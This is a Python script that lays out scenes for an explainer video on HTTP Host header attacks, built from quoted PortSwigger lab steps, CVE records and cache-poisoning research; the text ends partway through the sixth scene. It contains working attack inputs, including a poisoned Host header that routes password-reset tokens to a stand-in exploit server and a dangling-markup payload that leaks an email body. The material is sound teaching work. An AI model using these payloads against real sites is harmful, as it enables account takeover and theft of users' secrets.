#!/usr/bin/env python3
"""Authoring source for stage-plan-host.json (scene-compiler v4, SCALE).

HTTP Host Header explainer. One scene file per beat; 6-10 staged elements per
block; every beat reveals NEW material. Stage strings come only from the block's
VISUAL line or from researched plan_sources (recorded below).

FOCUS-SYNC: every beat's focus target is assigned from whisper WORD timestamps
(out/words.json): the words spoken in [t0,t1] score each element's reveal gate
(gate_text), and the best-matching gate is chosen, with a coverage pass that
guarantees every staged element is revealed at least once. Quiz blocks keep
their authored question/option/timer/answer order because the countdown hold is
a silent window.

    python3 tools/author_plan_host.py
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE / "tools"))
from stage_plan import parse_script, parse_srt, norm  # noqa: E402
from focus_audit import STOP, stem, toks  # noqa: E402

SCRIPT = "../portswigger-series/scripts/host-header/script.md"

# --------------------------------------------------------------------- layouts


def rows(*spec, top=-430.0, gap=14.0, width=1740.0):
    out, y = [], top
    for count, hh in spec:
        g = 16.0
        w = (width - g * (count - 1)) / count
        for i in range(count):
            out.append({"x": round(-width / 2 + i * (w + g) + w / 2, 1),
                        "y": round(y + hh / 2, 1), "w": round(w, 1), "h": round(hh, 1)})
        y += hh + gap
    return out


LAYOUTS = {
    "b01": rows((2, 235), (4, 190), (4, 180)),
    "b02": rows((3, 235), (3, 235), (3, 240)),
    "b03": rows((1, 220), (3, 200), (4, 180)),
    "b04": rows((3, 240), (3, 240)),
    "b05": rows((1, 290), (4, 200), (4, 190)),
    "b06": rows((2, 190), (4, 170), (4, 170)),
    "b07": rows((1, 420), (2, 180), (3, 140)),
    "b08": rows((1, 270), (4, 200), (4, 190)),
    "b09": rows((1, 270), (4, 200), (4, 190)),
    "b10": rows((1, 290), (4, 200), (4, 190)),
    "b11": rows((2, 230), (4, 195), (4, 185)),
    "b12": rows((2, 240), (4, 200), (4, 200)),
    "b13": rows((1, 300), (4, 200), (4, 190)),
    "b14": rows((1, 420), (2, 180), (3, 140)),
    "b15": rows((1, 300), (2, 240), (4, 200)),
    "b16": rows((1, 270), (4, 200), (4, 190)),
    "b17": rows((1, 300), (3, 210), (4, 190)),
}

# ------------------------------------------------------------------- step sets

ART = [("masthead", "stamp"), ("date", "wipe"), ("headline", "reveal"),
       ("line.0", "reveal"), ("line.1", "sweep")]
LAB = [("title", "reveal"), ("difficulty", "stamp"), ("blurb", "reveal"),
       ("creds", "wipe"), ("cta", "snap")]


def el(eid, typ, data, steps):
    return {"id": eid, "type": typ, "data": data, "steps": steps}


# ------------------------------------------------------------------- sources
# Fetched 2026-12-08; evidence strings are quoted passages.

PWS = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "HTTP Host header attacks",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header",
    "evidence": [
        "The HTTP Host header is a mandatory request header as of HTTP/1.1. It specifies the domain name that the client wants to access.",
        "A common analogy is the process of sending a letter to somebody who lives in an apartment building.",
        "The entire building has the same street address, but behind this street address there are many different apartments that each need to receive the correct mail somehow.",
        "HTTP Host header vulnerabilities typically arise due to the flawed assumption that the header is not user controllable.",
        "The Django framework provides the ALLOWED_HOSTS option in the settings file.",
        "It is also important to check that you do not support additional headers that may be used to construct these attacks, in particular X-Forwarded-Host.",
        "When using virtual hosting, you should avoid hosting internal-only websites and applications on the same server as public-facing content.",
        "One possible scenario is when a single web server hosts multiple websites or applications.",
        "Virtual hosts",
        "content delivery network (CDN)",
        "one IP address"],
}

LAB_BASIC = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Basic password reset poisoning",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning",
    "evidence": [
        "The user carlos will carelessly click on any links in emails that he receives. To solve the lab, log in to Carlos's account.",
        "You can log in to your own account using the following credentials: wiener:peter.",
        "Observe that you have received an email containing a link to reset your password.",
        "Notice that the URL contains the query parameter temp-forgot-password-token.",
        "In Burp Repeater, observe that you can change the Host header to an arbitrary value and still successfully trigger a password reset.",
        "change the Host header to your exploit server's domain name",
        "change the username parameter to carlos",
        "Go to your exploit server and open the access log.",
        "You will see a request for GET /forgot-password with the temp-forgot-password-token parameter containing Carlos's password reset token.",
        "Signed in as: carlos",
        "LAB SOLVED"],
}

LAB_AUTH = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Host header authentication bypass",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/lab-host-header-authentication-bypass",
    "evidence": [
        "This lab makes an assumption about the privilege level of the user based on the HTTP Host header.",
        "To solve the lab, access the admin panel and delete the user carlos.",
        "Browse to /robots.txt and observe that there is an admin panel at /admin.",
        "notice the error message, which reveals that the panel can be accessed by local users",
        "In Burp Repeater, change the Host header to localhost and send the request.",
        "Observe that you have now successfully accessed the admin panel, which provides the option to delete different users.",
        "Change the request line to GET /admin/delete?username=carlos",
        "Admin panel: local users only",
        "Disallow: /admin",
        "wiener:peter",
        "delete the user carlos"],
}

LAB_SSRF = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Routing-based SSRF",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/lab-host-header-routing-based-ssrf",
    "evidence": [
        "This lab is vulnerable to routing-based SSRF via the Host header.",
        "You can exploit this to access an insecure intranet admin panel located on an internal IP address.",
        "To solve the lab, access the internal admin panel located in the 192.168.0.0/24 range, then delete the user carlos.",
        "Insert Collaborator payload",
        "Go to the Collaborator tab and click Poll now.",
        "You should see a couple of network interactions in the table, including an HTTP request.",
        "This confirms that you are able to make the website's middleware issue requests to an arbitrary server.",
        "Host: 192.168.0.§0§",
        "From: 0 To: 255 Step: 1",
        "a single request received a 302 response redirecting you to /admin",
        "Click Start attack.",
        "GET /admin",
        "admin panel"],
}

LAB_PARSING = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: SSRF via flawed request parsing",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing",
    "evidence": [
        "This lab is vulnerable to routing-based SSRF due to its flawed parsing of the request's intended host.",
        "the website validates the Host header and blocks any requests in which it has been modified",
        "Observe that you can also access the home page by supplying an absolute URL in the request line",
        "GET https://YOUR-LAB-ID.web-security-academy.net/",
        "Notice that when you do this, modifying the Host header no longer causes your request to be blocked."],
}

LAB_CONN = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Host validation bypass via connection state attack",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack",
    "evidence": [
        "This lab is vulnerable to routing-based SSRF via the Host header.",
        "it makes assumptions about all requests on a connection based on the first request it receives",
        "access an internal admin panel located at 192.168.0.1/admin",
        "Change the path to /admin.",
        "Change Host header to 192.168.0.1.",
        "Duplicate the tab, then add both tabs to a new group.",
        "Change the path back to / and the Host header back to YOUR-LAB-ID.h1-web-security-academy.net",
        "validation happened once, on request one",
        "Send group in parallel"],
}

LAB_CACHE = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Web cache poisoning via ambiguous requests",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests",
    "evidence": [
        "This lab is vulnerable to web cache poisoning due to discrepancies in how the cache and the back-end application handle ambiguous requests.",
        "To solve the lab, poison the cache so the home page executes alert(document.cookie) in the victim's browser.",
        "the arbitrary value of your second Host header is reflected in an absolute URL used to import a script from /resources/js/tracking.js",
        "GET /?cb=123 HTTP/1.1",
        "Host: YOUR-LAB-ID.web-security-academy.net",
        "Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net",
        "Send the request a couple of times until you get a cache hit",
        "X-Cache: hit"],
}

LAB_DANGLING = {
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Password reset poisoning via dangling markup",
    "author": "PortSwigger",
    "date": "2026",
    "url": "https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup",
    "evidence": [
        "Observe that the link in the email simply points to the generic login page and the URL does not contain a password reset token.",
        "a new password is sent directly in the email body text",
        "this is being sanitized using the DOMPurify library before it is rendered by the browser",
        "you are able to add an arbitrary, non-numeric port to the Host header and still reach the site as normal",
        "Host: YOUR-LAB-ID.web-security-academy.net:arbitraryport",
        "your injected port is reflected inside a link as an unescaped, single-quoted string",
        "Host: YOUR-LAB-ID.web-security-academy.net:'<a href=\"//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/?",
        "most of the content is missing",
        "Notice that there is an entry for a request that begins GET /?/login'>",
        "which contains the rest of the email body, including the new password"],
}

NVD_WP = {
    "publisher": "NVD",
    "title": "CVE-2017-8295 Detail",
    "author": "NIST",
    "date": "May 04, 2017",
    "url": "https://nvd.nist.gov/vuln/detail/cve-2017-8295",
    "evidence": [
        "WordPress through 4.7.4 relies on the Host HTTP header for a password-reset e-mail message",
        "makes it easier for remote attackers to reset arbitrary passwords by making a crafted wp-login.php?action=lostpassword request",
        "transmission of the reset key to a mailbox on an attacker-controlled SMTP server",
        "CWE-640 Weak Password Recovery Mechanism for Forgotten Password",
        "NVD Published Date: May 04, 2017",
        "Base Score: 5.9 MEDIUM"],
}

DELL = {
    "publisher": "NVD",
    "title": "CVE-2021-21510 Detail",
    "author": "Dell",
    "date": "03/08/2021",
    "url": "https://nvd.nist.gov/vuln/detail/CVE-2021-21510",
    "evidence": [
        "Dell iDRAC8 versions prior to 2.75.100.75 contain a host header injection vulnerability.",
        "A remote unauthenticated attacker may potentially exploit this vulnerability by injecting arbitrary Host header values to poison a web-cache or trigger redirections.",
        "NVD Published Date: 03/08/2021",
        "iDRAC8 < 2.75.100.75"],
}

TYPO3 = {
    "publisher": "TYPO3",
    "title": "TYPO3-CORE-SA-2021-015: HTTP Host Header Injection in Request Handling",
    "author": "Oliver Hader",
    "date": "05 October 2021",
    "url": "https://news.typo3.com/security/advisory/typo3-core-sa-2021-015",
    "evidence": [
        "TYPO3 CMS is susceptible to host spoofing due to improper validation of the HTTP Host header.",
        "TYPO3 uses the HTTP Host header, for example, to generate absolute URLs during the frontend rendering process.",
        "This vulnerability is the same as described in TYPO3-CORE-SA-2014-001 (CVE-2014-3941).",
        "A regression, introduced during TYPO3 v11 development, led to this situation.",
        "trustedHostsPattern",
        "was not evaluated anymore, and reintroduced the vulnerability",
        "Update your instance to TYPO3 version 11.5.0 which addresses the problem described.",
        "CVE-2021-41114",
        "Release Date: October 5, 2021",
        "Affected Versions: 11.0.0-11.4.0"],
}

KETTLE = {
    "publisher": "PortSwigger Research",
    "title": "Practical Web Cache Poisoning",
    "author": "James Kettle",
    "date": "9 August 2018",
    "url": "https://portswigger.net/research/practical-web-cache-poisoning",
    "evidence": [
        "Published: Thursday, 9 August 2018",
        "Web caches sit between the user and the application server, where they save and serve copies of certain responses.",
        "Caches tackle this problem using the concept of cache keys",
        "any difference in the response triggered by an unkeyed input may be stored and served to other users",
        "GET /en?cb=1 HTTP/1.1 Host: www.redhat.com X-Forwarded-Host: canary",
        "the X-Forwarded-Host header has been used by the application to generate an Open Graph URL inside a meta tag",
        "<meta property=\"og:image\" content=\"https://canary/cms/social.png\" />",
        "Take this cache poisoning vulnerability in unity3d.com",
        "GET / HTTP/1.1 Host: unity3d.com X-Host: portswigger-labs.net",
        "Via: 1.1 varnish-v4",
        "<script src=\"https://portswigger-labs.net/sites/files/foo.js\"></script>",
        "Goodhire.com is evidently hosted on HubSpot",
        "GET / HTTP/1.1 Host: www.goodhire.com X-Forwarded-Host: portswigger-labs-4223616.hs-sites.com",
        "<script>alert(document.domain)</script>",
        "Cloudflare happily cached this response and served it to subsequent visitors.",
        "CF-Cache-Status: HIT"],
}

# ============================================================================ 01
B01 = {
    "part": 1, "zone": "FULL", "layout": "b01",
    "name": "Cold open: resetting carlos's password with one header",
    "context": "PortSwigger · Lab: Basic password reset poisoning · Host: EXPLOIT-SERVER.net",
    "elements": [
        el("lab", "LabCard", {
            "title": "Basic password reset poisoning", "difficulty": "APPRENTICE",
            "blurb": "carlos will carelessly click on any links in emails",
            "creds": "wiener:peter", "cta": "username=carlos", "publisher": "PortSwigger",
        }, LAB),
        el("req", "RequestEditor", {
            "title": "POST /forgot-password", "method": "POST", "path": "/forgot-password",
            "lines": ["Host: EXPLOIT-SERVER.net", "username=carlos"],
            "edit": {"at": 0, "label": "Host"}, "footer": "HTTP/1.1",
        }, [("line.0", "type"), ("line.1", "reveal"), ("edit", "snap")]),
        el("mail", "BrowserPage", {
            "url": "From: no-reply@EXPLOIT-SERVER.net", "title": "Password reset",
            "lines": ["https://EXPLOIT-SERVER.net/forgot-password?temp-forgot-password-token=8f2c..."],
            "status": "200 OK",
        }, [("url", "reveal"), ("title", "reveal"), ("line.0", "reveal"), ("line.1", "wipe")]),
        el("log", "TerminalPanel", {
            "title": "EXPLOIT SERVER ACCESS LOG", "prompt": "log$",
            "command": "GET /forgot-password?temp-forgot-password-token=8f2c...",
            "output": ["Host: EXPLOIT-SERVER.net", "username=carlos"],
        }, [("cmd", "type"), ("output", "reveal"), ("line.0", "reveal")]),
        el("login", "BrowserPage", {
            "url": "/login", "title": "Signed in as: carlos", "lines": ["carlos"],
            "status": "200 OK",
        }, [("url", "wipe"), ("title", "stamp"), ("line.0", "reveal")]),
        el("hist", "HttpHistory", {
            "caption": "PROXY · HTTP HISTORY",
            "rows": [
                {"method": "POST", "path": "/forgot-password", "status": "200", "note": "Host: EXPLOIT-SERVER.net"},
                {"method": "GET", "path": "/email", "status": "200", "note": "no-reply@EXPLOIT-SERVER.net"},
                {"method": "GET", "path": "/forgot-password", "status": "200", "note": "temp-forgot-password-token=8f2c..."}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "stamp")]),
        el("actors", "ActorGraph", {
            "title": "WHO WRITES THE ENVELOPE",
            "actors": [
                {"id": "browser", "label": "Browser", "sub": "POST /forgot-password"},
                {"id": "app", "label": "App", "sub": "Host: EXPLOIT-SERVER.net", "tone": "amber"},
                {"id": "exploit", "label": "exploit server", "sub": "access log", "tone": "coral"}],
            "edges": [
                {"from": "browser", "to": "app", "label": "Host: EXPLOIT-SERVER.net"},
                {"from": "app", "to": "exploit", "label": "GET /forgot-password?temp-forgot-password-token=8f2c...", "flag": True}],
        }, [("actor.0", "reveal"), ("actor.1", "reveal"), ("actor.2", "slide"), ("edge.0", "reveal"), ("edge.1", "stamp")]),
        el("tok", "TokenJourney", {
            "title": "THE TOKEN'S ROUTE",
            "stops": [
                {"label": "Browser", "sub": "POST /forgot-password"},
                {"label": "mail", "sub": "From: no-reply@EXPLOIT-SERVER.net", "tone": "amber"},
                {"label": "exploit server", "sub": "GET /forgot-password?temp-forgot-password-token=8f2c...", "tone": "coral"},
            ],
            "note": "access log",
        }, [("stop.0", "reveal"), ("stop.1", "reveal"), ("stop.2", "slide"), ("path", "wipe")]),
        el("ptl", "ProxyTimeline", {
            "caption": "PROXY · THE RESET",
            "events": [
                {"t": "0ms", "method": "POST", "path": "/forgot-password", "status": "200"},
                {"t": "8ms", "method": "GET", "path": "/forgot-password", "status": "200", "flag": "temp-forgot-password-token"},
            ],
        }, [("event.0", "reveal"), ("event.1", "stamp")]),
        el("count", "CounterBoard", {
            "title": "ONE HEADER",
            "stats": [{"label": "username", "from": 1, "to": 1},
                      {"label": "Host headers", "from": 0, "to": 1},
                      {"label": "accounts", "from": 0, "to": 1}],
        }, [("count.0", "reveal"), ("count.1", "count"), ("count.2", "stamp")])],
    "front": "log",
    "flow": [("req", 4), ("mail", 3), ("log", 3), ("login", 2), ("lab", 1), ("hist", 1), ("actors", 1), ("tok", 1), ("ptl", 1), ("count", 1)],
    "plan_sources": [LAB_BASIC, PWS],
}

# ============================================================================ 02
B02 = {
    "part": 1, "zone": "FULL", "layout": "b02",
    "name": "Real-world impact: WordPress, Dell iDRAC, TYPO3",
    "context": "NVD · CVE-2017-8295 · CVE-2021-21510 · TYPO3-CORE-SA-2021-015 · CWE-640",
    "elements": [
        el("tl", "TimelineBand", {
            "caption": "DISCLOSURE TIMELINE",
            "events": [
                {"date": "May 2017", "label": "WordPress CVE-2017-8295", "sub": "password-reset e-mail message from the Host HTTP header"},
                {"date": "March 2021", "label": "Dell iDRAC8 CVE-2021-21510", "sub": "poison a web-cache or trigger redirections"},
                {"date": "October 2021", "label": "TYPO3 CVE-2021-41114", "sub": "absolute URLs from the HTTP Host header"}],
        }, [("card.0", "reveal"), ("card.1", "reveal"), ("card.2", "stamp")]),
        el("wp", "ArticleCard", {
            "source": "NVD", "date": "May 04, 2017", "kicker": "CVE-2017-8295",
            "headline": "WordPress through 4.7.4",
            "lines": ["relies on the Host HTTP header for a password-reset e-mail message", "CWE-640 Weak Password Recovery Mechanism"],
        }, ART),
        el("dell", "VendorNotice", {
            "vendor": "Dell", "title": "CVE-2021-21510", "date": "March 2021",
            "lines": ["iDRAC8 < 2.75.100.75", "injecting arbitrary 'Host' header values to poison a web-cache or trigger redirections"],
        }, [("title", "reveal"), ("date", "stamp"), ("line.0", "reveal"), ("line.1", "reveal")]),
        el("typo", "VendorNotice", {
            "vendor": "TYPO3", "title": "TYPO3-CORE-SA-2021-015", "date": "5 October 2021",
            "lines": ["trustedHostsPattern", "absolute URLs", "fixed in 11.5.0"],
        }, [("title", "reveal"), ("date", "stamp"), ("line.0", "reveal"), ("line.1", "reveal"), ("line.2", "stamp")]),
        el("src", "SourceRail", {
            "title": "SOURCES",
            "sources": [
                {"name": "NVD CVE-2017-8295", "date": "May 04, 2017", "tag": "wordpress"},
                {"name": "NVD CVE-2021-21510", "date": "March 2021", "tag": "dell"},
                {"name": "TYPO3 advisory", "date": "5 October 2021", "tag": "typo3"}],
        }, [("src.0", "reveal"), ("src.1", "reveal"), ("src.2", "reveal")]),
        el("ev", "EvidenceTable", {
            "title": "THE PAPER TRAIL",
            "rows": [
                {"observed": "WordPress through 4.7.4", "means": "password-reset e-mail message", "tone": "bad"},
                {"observed": "Dell iDRAC8", "means": "injecting arbitrary 'Host' header values", "tone": "bad"},
                {"observed": "TYPO3 v11 regression", "means": "absolute URLs", "tone": "warn"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("quote", "ResearchQuote", {
            "kicker": "CVE-2017-8295",
            "quote": "relies on the Host HTTP header for a password-reset e-mail message",
            "attribution": "NVD", "source": "CVE-2017-8295",
        }, [("quote", "type"), ("attribution", "reveal")]),
        el("impact", "ImpactMeter", {
            "title": "THREE PRODUCTS",
            "bars": [
                {"label": "WordPress", "value": 0.7, "display": "4.7.4", "note": "through"},
                {"label": "Dell", "value": 0.6, "display": "2.75.100.75", "note": "prior to"},
                {"label": "TYPO3", "value": 0.5, "display": "11.5.0", "note": "fixed in"}],
        }, [("bar.0", "count"), ("bar.1", "count"), ("bar.2", "stamp")]),
        el("count", "CounterBoard", {
            "title": "PUBLICATION DATES",
            "stats": [{"label": "CVE 2017", "from": 0, "to": 1},
                      {"label": "CVE 2021", "from": 0, "to": 2},
                      {"label": "years", "from": 2017, "to": 2021}],
        }, [("count.0", "reveal"), ("count.1", "reveal"), ("count.2", "count")])],
    "flow": [("tl", 3), ("wp", 3), ("dell", 3), ("typo", 3), ("src", 1), ("ev", 1), ("quote", 1), ("impact", 1), ("count", 1)],
    "plan_sources": [NVD_WP, DELL, TYPO3, PWS],
}

# ============================================================================ 03
B03 = {
    "part": 1, "zone": "L/R SPLIT", "layout": "b03",
    "name": "Building The Routing Stack and the apartment mailroom",
    "context": "The Routing Stack · one street address · 203.0.113.10",
    "elements": [
        el("stack", "DanceBand", {
            "title": "The Routing Stack",
            "nodes": ["Browser", "Host: shop.example.com", "CDN cache", "Load balancer", "Back-end vhost", "Absolute URL"],
            "flaws": [{"at": 1, "label": "Host: shop.example.com"}],
            "highlight": 1,
        }, [("node.0", "reveal"), ("node.1", "reveal"), ("node.2", "reveal"), ("node.3", "reveal"),
            ("node.4", "reveal"), ("node.5", "slide"), ("flaw.0", "stamp")]),
        el("mail", "ActorGraph", {
            "title": "THE APARTMENT MAILROOM",
            "actors": [
                {"id": "street", "label": "one street address"},
                {"id": "box", "label": "4B", "sub": "Apt 4B"},
                {"id": "envelope", "label": "envelope", "sub": "Apt 4B", "tone": "amber"}],
            "edges": [{"from": "street", "to": "box", "label": "Apt 4B"}],
        }, [("actor.0", "reveal"), ("actor.1", "reveal"), ("actor.2", "slide"), ("edge.0", "stamp")]),
        el("lsplit", "FlowLanes", {
            "left": {"title": "one street address", "tone": "mint",
                     "lines": ["mailboxes 1A", "4B", "7C", "Apt 4B"]},
            "right": {"title": "203.0.113.10", "tone": "amber",
                      "lines": ["shop.example.com", "admin.internal", "blog.example.com"]},
        }, [("left.0", "reveal"), ("left.1", "reveal"), ("right.0", "reveal"), ("right.1", "reveal"), ("right.2", "reveal")]),
        el("steps", "StepLadder", {
            "title": "ONE IP, SEVERAL HOSTS",
            "steps": [
                {"n": "1", "label": "shop.example.com", "sub": "203.0.113.10"},
                {"n": "2", "label": "admin.internal", "sub": "203.0.113.10"},
                {"n": "3", "label": "blog.example.com", "sub": "203.0.113.10"},
                {"n": "4", "label": "Host: shop.example.com", "sub": "the apartment number"}],
        }, [("step.0", "reveal"), ("step.1", "reveal"), ("step.2", "reveal"), ("step.3", "stamp")]),
        el("dns", "DnsZone", {
            "zone": "example.com",
            "records": [
                {"name": "shop", "type": "A", "value": "203.0.113.10"},
                {"name": "admin.internal", "type": "vhost", "value": "203.0.113.10", "flag": True},
                {"name": "blog", "type": "A", "value": "203.0.113.10"}],
        }, [("root", "reveal"), ("node.0", "reveal"), ("node.1", "stamp"), ("node.2", "reveal")]),
        el("status", "StatusTable", {
            "caption": "VIRTUAL HOSTS ON ONE IP",
            "rows": [
                {"method": "vhost", "path": "shop.example.com", "status": "203.0.113.10"},
                {"method": "vhost", "path": "admin.internal", "status": "203.0.113.10"},
                {"method": "vhost", "path": "blog.example.com", "status": "203.0.113.10"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "stamp")]),
        el("count", "CounterBoard", {
            "title": "THE ANALOGY",
            "stats": [{"label": "street address", "from": 0, "to": 1},
                      {"label": "mailboxes", "from": 0, "to": 100},
                      {"label": "IP address", "from": 0, "to": 1}],
        }, [("count.0", "reveal"), ("count.1", "count"), ("count.2", "stamp")]),
        el("rule", "RuleBanner", {
            "text": "one street address", "tag": "MAILROOM",
            "icon": "\uf0e0", "color": "#8CCB9A",
        }, [("text", "wipe"), ("banner", "pulse")])],
    "flow": [("stack", 6), ("mail", 3), ("lsplit", 2), ("steps", 2), ("dns", 1), ("status", 1), ("count", 1), ("rule", 1)],
    "plan_sources": [PWS, KETTLE],
}

# ============================================================================ 04
B04 = {
    "part": 1, "zone": "LOWER THIRD", "layout": "b04",
    "name": "Host is input, not identity",
    "context": "HTTP/1.1 · Host: shop.example.com · client-controlled · PortSwigger · CDN cache",
    "elements": [
        el("stack", "DanceBand", {
            "title": "The Routing Stack",
            "nodes": ["Browser", "Host: shop.example.com", "CDN cache", "Load balancer", "Back-end vhost", "Absolute URL"],
            "flaws": [{"at": 1, "label": "client-controlled"}],
            "highlight": 1,
        }, [("node.1", "pulse"), ("flaw.0", "stamp")]),
        el("stamp", "StampCard", {
            "stamp": "client-controlled", "sub": "Host: shop.example.com",
        }, [("stamp", "stamp"), ("card", "reveal")]),
        el("rule", "RuleBanner", {
            "text": "HTTP/1.1 made Host mandatory; nothing makes it trustworthy",
            "tag": "LOWER THIRD", "icon": "\uf0e7", "color": "#D8BE73",
        }, [("text", "wipe"), ("banner", "pulse")]),
        el("hdr", "HeaderInspector", {
            "title": "HOST HEADER", "pairs": [
                {"k": "Host", "v": "shop.example.com", "flag": True},
                {"k": "HTTP/1.1", "v": "mandatory request header"}], "footer": "client-controlled",
        }, [("pair.0", "reveal"), ("pair.1", "reveal")]),
        el("readers", "ActorGraph", {
            "title": "THREE READERS",
            "actors": [
                {"id": "client", "label": "Browser", "sub": "Host: shop.example.com"},
                {"id": "cache", "label": "CDN cache", "tone": "amber"},
                {"id": "lb", "label": "Load balancer", "tone": "amber"}],
            "edges": [{"from": "client", "to": "cache", "label": "Host"}, {"from": "client", "to": "lb", "label": "Host"}],
        }, [("actor.0", "reveal"), ("actor.1", "reveal"), ("actor.2", "slide"), ("edge.0", "reveal"), ("edge.1", "stamp")]),
        el("count", "CounterBoard", {
            "title": "WHO READS IT",
            "stats": [{"label": "readers", "from": 0, "to": 3},
                      {"label": "Host headers", "from": 0, "to": 1},
                      {"label": "validation", "from": 0, "to": 0}],
        }, [("count.0", "count"), ("count.1", "reveal"), ("count.2", "stamp")])],
    "flow": [("stack", 3), ("stamp", 2), ("rule", 1), ("hdr", 2), ("readers", 2), ("count", 1)],
    "plan_sources": [PWS],
}

# ============================================================================ 05
B05 = {
    "part": 2, "zone": "L/R SPLIT", "layout": "b05",
    "name": "The absolute URL is the vulnerability",
    "context": "https://shop.example.com/forgot-password?token=9c1e... · HTTP_HOST",
    "elements": [
        el("code", "CodePanel", {
            "title": "PASSWORD RESET", "language": "php",
            "lines": ["$host = $_SERVER['HTTP_HOST'];",
                      "$link = \"https://$host/forgot-password?token=$token\";",
                      "mail($user, \"Reset\", $link);"],
        }, [("line.0", "type"), ("line.1", "type"), ("line.2", "reveal")]),
        el("mail", "BrowserPage", {
            "url": "https://shop.example.com/forgot-password?token=9c1e...",
            "title": "Reset your password",
            "lines": ["https://shop.example.com/forgot-password?token=9c1e..."],
        }, [("url", "reveal"), ("title", "reveal"), ("line.0", "reveal")]),
        el("diff", "DiffPanel", {
            "title": "ONLY THE DOMAIN MOVES",
            "left": {"label": "shop.example.com", "lines": ["https://shop.example.com/forgot-password?token=9c1e..."]},
            "right": {"label": "EXPLOIT-SERVER.net", "lines": ["https://EXPLOIT-SERVER.net/forgot-password?token=9c1e..."]},
        }, [("l.0", "reveal"), ("r.0", "stamp")]),
        el("url", "UrlInspector", {
            "title": "THE ABSOLUTE URL", "url": "https://shop.example.com/forgot-password?token=9c1e...",
            "parts": [
                {"label": "scheme", "value": "https"},
                {"label": "host", "value": "shop.example.com", "flag": True},
                {"label": "path", "value": "/forgot-password"},
                {"label": "token", "value": "9c1e..."}],
        }, [("url", "reveal"), ("part.0", "reveal"), ("part.1", "stamp"), ("part.2", "reveal"), ("part.3", "reveal")]),
        el("exch", "BrowserExchange", {
            "url": "GET /forgot-password?token=9c1e...", "method": "GET",
            "path": "/forgot-password?token=9c1e...", "request": ["Host: shop.example.com"],
            "status": "200 OK", "response": ["Reset your password"],
        }, [("url", "reveal"), ("request", "reveal"), ("response", "reveal")]),
        el("token", "TokenCard", {
            "title": "RESET TOKEN", "token": "token=9c1e...",
            "chips": [{"k": "Host", "v": "shop.example.com", "flag": True}, {"k": "path", "v": "/forgot-password"}],
            "note": "the token stays fixed",
        }, [("token", "reveal"), ("chip.0", "stamp"), ("chip.1", "reveal"), ("note", "wipe")]),
        el("steps", "StepLadder", {
            "title": "THREE LINES",
            "steps": [{"n": "1", "label": "reads Host"}, {"n": "2", "label": "appends slash forgot password"},
                      {"n": "3", "label": "adds the token"}, {"n": "4", "label": "mails the link"}],
        }, [("step.0", "reveal"), ("step.1", "reveal"), ("step.2", "reveal"), ("step.3", "stamp")]),
        el("kill", "KillChain", {
            "title": "THE RESET CHAIN",
            "steps": [{"label": "reads Host"}, {"label": "appends slash forgot password"},
                      {"label": "adds the token"}, {"label": "mails the link"}],
        }, [("step.0", "reveal"), ("step.1", "reveal"), ("step.2", "reveal"), ("step.3", "stamp")]),
        el("gate", "GateSimulator", {
            "title": "THE LINK IS CORRECT", "gate": "/forgot-password",
            "lanes": [
                {"name": "the link", "detail": "https://shop.example.com/forgot-password?token=9c1e...", "verdict": "ALLOW"},
                {"name": "the token", "detail": "9c1e...", "verdict": "ALLOW", "note": "real"},
                {"name": "the domain", "detail": "EXPLOIT-SERVER.net", "verdict": "DENY", "note": "attacker's"}],
        }, [("gate", "reveal"), ("lane.0", "reveal"), ("lane.1", "reveal"), ("lane.2", "stamp")])],
    "flow": [("code", 4), ("mail", 2), ("diff", 2), ("url", 3), ("token", 2), ("exch", 1), ("steps", 1), ("kill", 1), ("gate", 1)],
    "plan_sources": [PWS, LAB_BASIC],
}

# ============================================================================ 06
B06 = {
    "part": 2, "zone": "L/R SPLIT", "layout": "b06",
    "name": "Walkthrough: Basic password reset poisoning",
    "context": "PortSwigger · APPRENTICE · carlos will carelessly click on any links in emails · Burp Repeater",
    "elements": [
        el("lab", "LabCard", {
            "title": "Basic password reset poisoning", "difficulty": "APPRENTICE",
            "blurb": "carlos will carelessly click on any links in emails",
            "creds": "wiener:peter", "cta": "LAB SOLVED", "publisher": "PortSwigger",
        }, LAB),
        el("hist", "HttpHistory", {
            "caption": "PROXY · HTTP HISTORY",
            "rows": [
                {"method": "POST", "path": "/forgot-password", "status": "200", "note": "trigger email"},
                {"method": "GET", "path": "/email", "status": "200", "note": "temp-forgot-password-token"},
                {"method": "GET", "path": "/forgot-password", "status": "200", "note": "username=carlos"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "stamp")]),
        el("rep", "RepeaterTabs", {
            "url": "POST /forgot-password",
            "tabs": [
                {"name": "Host: EXPLOIT-SERVER.net", "body": "username=carlos", "status": "200 OK"},
                {"name": "Host: EXPLOIT-SERVER.net", "body": "username=carlos", "status": "200 OK"},
